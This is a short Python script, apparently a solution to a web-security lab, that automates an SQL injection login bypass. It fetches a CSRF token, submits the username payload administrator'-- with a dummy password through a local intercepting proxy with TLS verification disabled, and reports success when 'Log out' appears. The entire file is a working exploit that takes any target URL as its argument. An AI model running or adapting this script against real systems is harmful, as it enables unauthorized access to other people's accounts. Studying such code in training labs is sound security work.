import requests
import sys
import urllib3
import urllib
from bs4 import BeautifulSoup
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def get_csrf_token(s,url):
	r=s.get(url,verify=False,proxies=proxies)
	soup=BeautifulSoup(r.text,'html.parser')
	csrf=soup.find("input")['value']
	return csrf

def sqli_login_bypass(s,url):
	csrf=get_csrf_token(s,url)
	payload="administrator'--"
	data={'csrf':csrf,'username':payload,'password':'doesnotmatter'}
	r=s.post(url,data=data,verify=False,proxies=proxies)
	print(r.text)
	if "Log out" in r.text:
		print("[+] Congratulations login was successful")
	else:
		print("[-] Failed login was not successful")

if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[-] Usage python3 {sys.argv} https://vlunerablewebsite.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	sqli_login_bypass(s,url)
